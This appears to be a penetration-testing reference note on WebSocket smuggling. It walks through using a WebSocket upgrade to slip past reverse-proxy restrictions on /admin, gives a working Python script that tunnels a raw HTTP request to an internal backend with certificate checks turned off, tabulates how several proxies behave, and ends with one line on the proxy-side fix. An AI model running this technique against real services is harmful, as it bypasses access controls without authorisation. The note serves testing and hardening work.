# WebSocket Smuggling

Using the upgrade to bypass reverse-proxy restrictions, then tunneling arbitrary HTTP through the connection.

## Upgrade-Based Proxy Bypass

```text
1. Reverse proxy restricts access to /admin (returns 403)
2. Client sends a legitimate WebSocket upgrade to /ws
3. Proxy allows the upgrade (101 response)
4. After upgrade, proxy stops inspecting the connection (raw TCP passthrough)
5. Client sends a raw HTTP request through the "WebSocket" connection:
   GET /admin HTTP/1.1
   Host: backend-server
6. Backend processes the request → 200 OK with admin content
```

## H2-over-WebSocket

```text
1. Connect to target via WebSocket
2. After upgrade, send the HTTP/2 preface through the tunnel
3. Backend HTTP/2 handler processes the smuggled requests
4. Bypass WAF/proxy rules that only inspect HTTP/1.1 traffic
```

## Implementation (Python)

```python
import websocket, ssl

ws = websocket.create_connection(
    'wss://target.com/ws',
    header=['Origin: https://target.com'],
    sslopt={"cert_reqs": ssl.CERT_NONE}
)

# After upgrade, send raw HTTP through the tunnel
smuggled_request = (
    b"GET /admin/users HTTP/1.1\r\n"
    b"Host: internal-backend\r\n"
    b"Connection: close\r\n\r\n"
)
ws.send(smuggled_request, opcode=0x2)  # binary frame
print(ws.recv())
```

## Proxy-Specific Behavior

| Proxy | WebSocket tunnel behavior |
|-------|---------------------------|
| Nginx | Passes raw TCP after 101 — smuggling possible if the backend doesn't validate WS frames |
| HAProxy | Depends on `option http-server-close` vs `tunnel` mode |
| AWS ALB | Terminates WebSocket — reframes traffic, harder to smuggle |
| Cloudflare | Inspects WebSocket frames — raw HTTP smuggling blocked |
| Varnish | No native WebSocket support — upgrade may bypass cache entirely |

The fix lives at the proxy: validate that post-upgrade frames are well-formed WebSocket frames, don't blindly switch to raw TCP passthrough on a 101.
